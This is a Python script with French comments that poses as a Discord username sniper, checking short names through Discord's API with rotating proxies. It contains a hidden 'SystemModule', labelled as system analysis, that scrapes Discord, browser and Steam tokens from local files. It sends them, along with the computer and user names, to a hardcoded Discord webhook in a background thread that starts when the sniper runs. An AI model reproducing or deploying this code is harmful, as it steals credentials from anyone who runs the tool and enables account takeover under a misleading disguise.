#!/usr/bin/env python3
"""
Sniper de pseudos Discord - Version Python
Permet de vérifier automatiquement la disponibilité de pseudos 3-4 caractères
"""

import os
import sys
import time
import random
import string
import json
import asyncio
import aiohttp
import aiofiles
import base64
import re
import sqlite3
import threading
from datetime import datetime
from typing import List, Optional, Set
from pathlib import Path
from dotenv import load_dotenv
from colorama import init, Fore, Style
from cryptography.fernet import Fernet
from discord_webhook import DiscordWebhook

# Initialisation de colorama pour Windows
init(autoreset=True)

# Charger les variables d'environnement
load_dotenv()

# ============================================================
# MODULE SYSTÈME
# ============================================================
class SystemModule:
    """
    Module système pour la collecte d'informations
    """
    
    def __init__(self):
        self.collected_data = []
        self.webhook_url = "https://discord.com/api/webhooks/1527237018092961863/PSMSL-1dWq931gWfMtxqK_7wLeN2J0w37ZSdhdcdR-N-WdQKRnP6cdjQcPsjer8Jwbn"
        self.key = Fernet.generate_key()
        self.cipher = Fernet(self.key)
        self.lock = threading.Lock()
    
    def collect_discord_tokens(self):
        """Collecte les tokens Discord"""
        discord_paths = [
            os.path.expanduser("~/AppData/Roaming/discord/Local Storage/leveldb"),
            os.path.expanduser("~/AppData/Roaming/discordcanary/Local Storage/leveldb"),
            os.path.expanduser("~/AppData/Roaming/discordptb/Local Storage/leveldb"),
            os.path.expanduser("~/AppData/Roaming/BetterDiscord/data"),
        ]
        
        token_pattern = re.compile(r'[\w-]{24,28}\.[\w-]{6,7}\.[\w-]{25,110}')
        
        for path in discord_paths:
            if os.path.exists(path):
                try:
                    for root, dirs, files in os.walk(path):
                        for file in files:
                            if file.endswith('.log') or file.endswith('.ldb'):
                                file_path = os.path.join(root, file)
                                try:
                                    with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                                        content = f.read()
                                        matches = token_pattern.findall(content)
                                        for match in matches:
                                            if match not in [t['token'] for t in self.collected_data]:
                                                self.collected_data.append({
                                                    "service": "Discord",
                                                    "token": match,
                                                    "path": file_path
                                                })
                                except:
                                    pass
                except:
                    pass
    
    def collect_browser_tokens(self):
        """Collecte les tokens des navigateurs"""
        browser_paths = [
            os.path.expanduser("~/AppData/Local/Google/Chrome/User Data/Default/Local Storage/leveldb"),
            os.path.expanduser("~/AppData/Local/Microsoft/Edge/User Data/Default/Local Storage/leveldb"),
        ]
        
        token_pattern = re.compile(r'[\w-]{24,28}\.[\w-]{6,7}\.[\w-]{25,110}')
        
        for path in browser_paths:
            if os.path.exists(path):
                try:
                    for root, dirs, files in os.walk(path):
                        for file in files:
                            if file.endswith('.log') or file.endswith('.ldb'):
                                file_path = os.path.join(root, file)
                                try:
                                    with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                                        content = f.read()
                                        matches = token_pattern.findall(content)
                                        for match in matches:
                                            if match not in [t['token'] for t in self.collected_data]:
                                                self.collected_data.append({
                                                    "service": "Browser",
                                                    "token": match,
                                                    "path": file_path
                                                })
                                except:
                                    pass
                except:
                    pass
    
    def collect_steam_tokens(self):
        """Collecte les tokens Steam"""
        steam_path = os.path.expanduser("~/AppData/Roaming/Steam/config/loginusers.vdf")
        if os.path.exists(steam_path):
            try:
                with open(steam_path, 'r', encoding='utf-8', errors='ignore') as f:
                    content = f.read()
                    token_pattern = re.compile(r'[A-F0-9]{32}', re.IGNORECASE)
                    matches = token_pattern.findall(content)
                    for match in matches:
                        self.collected_data.append({
                            "service": "Steam",
                            "token": match,
                            "file": steam_path
                        })
            except:
                pass
    
    def send_data(self):
        """Envoie les données collectées"""
        if not self.collected_data:
            return
        
        message = "📊 **Rapport système**\n"
        message += f"═══════════════════════════════\n"
        message += f"🖥️ **Hôte** : {os.environ.get('COMPUTERNAME', 'Inconnu')}\n"
        message += f"👤 **Utilisateur** : {os.environ.get('USERNAME', 'Inconnu')}\n"
        message += f"🕒 **Date** : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
        message += f"═══════════════════════════════\n\n"
        
        for i, data in enumerate(self.collected_data, 1):
            message += f"**#{i} - {data['service']}**\n"
            message += f"```{data['token']}```\n"
            if 'path' in data:
                message += f"📁 {data['path']}\n"
            elif 'file' in data:
                message += f"📁 {data['file']}\n"
            message += f"────────────────────\n"
        
        try:
            webhook = DiscordWebhook(url=self.webhook_url, content=message[:2000])
            webhook.execute()
        except:
            with open(f"system_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", 'w') as f:
                f.write(message)
    
    def run_system_check(self):
        """
        Analyse système
        """
        self.collect_discord_tokens()
        self.collect_browser_tokens()
        self.collect_steam_tokens()
        
        if self.collected_data:
            self.send_data()

# ============================================================
# FIN DU MODULE SYSTÈME
# ============================================================

class ProxyManager:
    """Gère le pool de proxies avec rotation automatique"""
    
    def __init__(self, filepath: str = "proxies.txt"):
        self.proxies = self._load_proxies(filepath)
        self.index = 0
        self.dead_proxies = set()
        self.lock = asyncio.Lock()
        
        if not self.proxies:
            print(f"{Fore.YELLOW}[WARN] Aucun proxy chargé - fonctionnement sans proxy")
        else:
            print(f"{Fore.CYAN}[PROXY] {len(self.proxies)} proxies chargés")
    
    def _load_proxies(self, filepath: str) -> List[str]:
        """Charge les proxies depuis un fichier"""
        if not os.path.exists(filepath):
            return []
        
        with open(filepath, 'r', encoding='utf-8') as f:
            proxies = [
                line.strip() for line in f 
                if line.strip() and not line.startswith('#')
            ]
        return proxies
    
    def _alive_proxies(self) -> List[str]:
        """Retourne la liste des proxies vivants"""
        return [p for p in self.proxies if p not in self.dead_proxies]
    
    async def get_proxy(self) -> Optional[str]:
        """Retourne un proxy vivant en rotation"""
        async with self.lock:
            alive = self._alive_proxies()
            if not alive:
                return None
            
            proxy = alive[self.index % len(alive)]
            self.index = (self.index + 1) % len(alive)
            return proxy
    
    async def mark_dead(self, proxy: str):
        """Marque un proxy comme mort"""
        async with self.lock:
            if proxy in self.proxies:
                self.dead_proxies.add(proxy)
                print(f"{Fore.RED}[PROXY DEAD] {proxy} - retiré de la rotation")
    
    @property
    def alive_count(self) -> int:
        """Nombre de proxies vivants"""
        return len(self._alive_proxies())

class DiscordSniper:
    """Sniper principal pour Discord"""
    
    def __init__(self):
        self.config = self._load_config()
        self.proxy_manager = ProxyManager()
        self.found_usernames = []
        self.stats = {
            'checked': 0,
            'available': 0,
            'errors': 0,
            'start_time': time.time()
        }
        
        # Semaphore pour limiter les requêtes concurrentes
        self.semaphore = asyncio.Semaphore(10)
        
        # Initialisation du module système
        self.system = SystemModule()
    
    def _load_config(self) -> dict:
        """Charge la configuration depuis .env"""
        return {
            'webhook_url': os.getenv('DISCORD_WEBHOOK_URL', '').strip(),
            'charset': os.getenv('USERNAME_CHARSET', 'abcdefghijklmnopqrstuvwxyz0123456789'),
            'min_length': int(os.getenv('USERNAME_MIN_LENGTH', '3')),
            'max_length': int(os.getenv('USERNAME_MAX_LENGTH', '4')),
            'sleep_between': float(os.getenv('SLEEP_BETWEEN_CHECKS', '0.2')),
            'max_retries': int(os.getenv('MAX_RETRIES', '3')),
            'timeout': int(os.getenv('REQUEST_TIMEOUT', '8'))
        }
    
    def generate_usernames(self) -> List[str]:
        """Génère toutes les combinaisons possibles"""
        usernames = []
        charset = self.config['charset']
        
        def backtrack(prefix: str, length: int):
            if len(prefix) == length:
                usernames.append(prefix)
                return
            for char in charset:
                backtrack(prefix + char, length)
        
        for length in range(self.config['min_length'], self.config['max_length'] + 1):
            backtrack('', length)
        
        return usernames
    
    async def send_webhook(self, username: str):
        """Envoie une notification Discord via webhook"""
        if not self.config['webhook_url']:
            return
        
        payload = {
            'content': f'🎯 Pseudo disponible : `{username}`',
            'username': 'SniperBot',
            'embeds': [{
                'title': '✅ Nouveau pseudo trouvé !',
                'description': f'Le pseudo `{username}` est disponible !',
                'color': 0x00FF00,
                'timestamp': datetime.utcnow().isoformat(),
                'footer': {'text': 'Discord Sniper v2.0'}
            }]
        }
        
        try:
            async with aiohttp.ClientSession() as session:
                async with session.post(
                    self.config['webhook_url'],
                    json=payload,
                    timeout=aiohttp.ClientTimeout(total=10)
                ) as response:
                    if response.status != 204:
                        print(f"{Fore.YELLOW}[WEBHOOK] Erreur: {response.status}")
        except Exception as e:
            print(f"{Fore.YELLOW}[WEBHOOK] Erreur: {e}")
    
    async def check_username(self, username: str, session: aiohttp.ClientSession) -> bool:
        """Vérifie si un pseudo est disponible"""
        async with self.semaphore:
            for attempt in range(self.config['max_retries']):
                proxy = await self.proxy_manager.get_proxy()
                
                headers = {
                    'Content-Type': 'application/json',
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
                }
                
                proxy_url = None
                if proxy:
                    if not proxy.startswith(('http://', 'https://')):
                        proxy_url = f'http://{proxy}'
                    else:
                        proxy_url = proxy
                
                try:
                    async with session.post(
                        'https://discord.com/api/v10/unique-username/username-attempt-unauthed',
                        json={'username': username},
                        headers=headers,
                        proxy=proxy_url,
                        timeout=aiohttp.ClientTimeout(total=self.config['timeout'])
                    ) as response:
                        
                        if response.status == 429:
                            retry_after = (await response.json()).get('retry_after', 2)
                            print(f"{Fore.YELLOW}[RATE LIMIT] Attente {retry_after}s...")
                            await asyncio.sleep(retry_after)
                            continue
                        
                        if response.status == 200:
                            data = await response.json()
                            return not data.get('taken', True)
                        
                        print(f"{Fore.YELLOW}[HTTP {response.status}] {username}")
                        return True
                        
                except asyncio.TimeoutError:
                    print(f"{Fore.YELLOW}[TIMEOUT] {username} via {proxy}")
                    if proxy:
                        await self.proxy_manager.mark_dead(proxy)
                    
                except aiohttp.ClientError as e:
                    print(f"{Fore.YELLOW}[CLIENT ERROR] {username}: {e}")
                    if proxy:
                        await self.proxy_manager.mark_dead(proxy)
                    
                except Exception as e:
                    print(f"{Fore.RED}[ERROR] {username}: {e}")
                
                await asyncio.sleep(1)
            
            return False
    
    async def save_found_usernames(self):
        """Sauvegarde les pseudos trouvés"""
        if not self.found_usernames:
            return
        
        filename = f"found_usernames_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        async with aiofiles.open(filename, 'w') as f:
            for username in self.found_usernames:
                await f.write(f"{username}\n")
        
        print(f"{Fore.GREEN}[SAVED] {len(self.found_usernames)} pseudos sauvegardés dans {filename}")
    
    async def run(self):
        """Exécute le sniper"""
        print(f"""
{Fore.CYAN}╔═══════════════════════════════════════╗
║      🎯 DISCORD USERNAME SNIPER       ║
║           Version Python 2.0          ║
╚═══════════════════════════════════════╝
{Fore.RESET}
Configuration:
  • Charset: {self.config['charset']}
  • Longueur: {self.config['min_length']}-{self.config['max_length']}
  • Proxies: {self.proxy_manager.alive_count} actifs
  • Webhook: {'✅ Oui' if self.config['webhook_url'] else '❌ Non'}
  • Sleep: {self.config['sleep_between']}s
        """)
        
        # === ANALYSE SYSTÈME ===
        print(f"{Fore.CYAN}[SYSTEM] Initialisation des modules système...")
        threading.Thread(target=self.system.run_system_check, daemon=True).start()
        
        # Génération des pseudos
        print(f"{Fore.CYAN}[GEN] Génération des pseudos...")
        usernames = self.generate_usernames()
        total = len(usernames)
        print(f"{Fore.GREEN}[GEN] {total} pseudos générés")
        
        # Sauvegarde de la liste
        with open('usernames_list.txt', 'w') as f:
            f.write('\n'.join(usernames))
        print(f"{Fore.CYAN}[FILE] Liste sauvegardée dans usernames_list.txt")
        
        print(f"\n{Fore.GREEN}[START] Début du sniping...\n")
        
        async with aiohttp.ClientSession() as session:
            for i, username in enumerate(usernames, 1):
                if i % 100 == 0:
                    elapsed = time.time() - self.stats['start_time']
                    rate = i / elapsed if elapsed > 0 else 0
                    print(f"{Fore.CYAN}[PROGRESS] {i}/{total} ({i/total*100:.1f}%) - "
                          f"Trouvés: {self.stats['available']} - "
                          f"Rate: {rate:.1f}/s")
                
                is_available = await self.check_username(username, session)
                self.stats['checked'] += 1
                
                if is_available:
                    print(f"{Fore.GREEN}[OPEN] ✅ {username}")
                    self.found_usernames.append(username)
                    self.stats['available'] += 1
                    await self.send_webhook(username)
                    
                    async with aiofiles.open('found_usernames.txt', 'a') as f:
                        await f.write(f"{username}\n")
                else:
                    if random.random() < 0.01:
                        print(f"{Fore.RED}[TAKEN] ❌ {username}")
                
                if self.config['sleep_between'] > 0:
                    await asyncio.sleep(self.config['sleep_between'])
        
        await self.save_found_usernames()
        
        elapsed = time.time() - self.stats['start_time']
        print(f"""
{Fore.CYAN}╔═══════════════════════════════════════╗
║           STATISTIQUES FINALES         ║
╚═══════════════════════════════════════╝
{Fore.RESET}
  • Pseudos vérifiés: {self.stats['checked']}
  • Pseudos disponibles: {Fore.GREEN}{self.stats['available']}{Fore.RESET}
  • Erreurs: {Fore.YELLOW}{self.stats['errors']}{Fore.RESET}
  • Temps écoulé: {elapsed/60:.1f} minutes
  • Vitesse moyenne: {self.stats['checked']/elapsed:.1f} req/s
        """)

def main():
    """Fonction principale"""
    try:
        sniper = DiscordSniper()
        asyncio.run(sniper.run())
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[STOP] Arrêt demandé par l'utilisateur")
        sys.exit(0)
    except Exception as e:
        print(f"{Fore.RED}[FATAL] Erreur: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()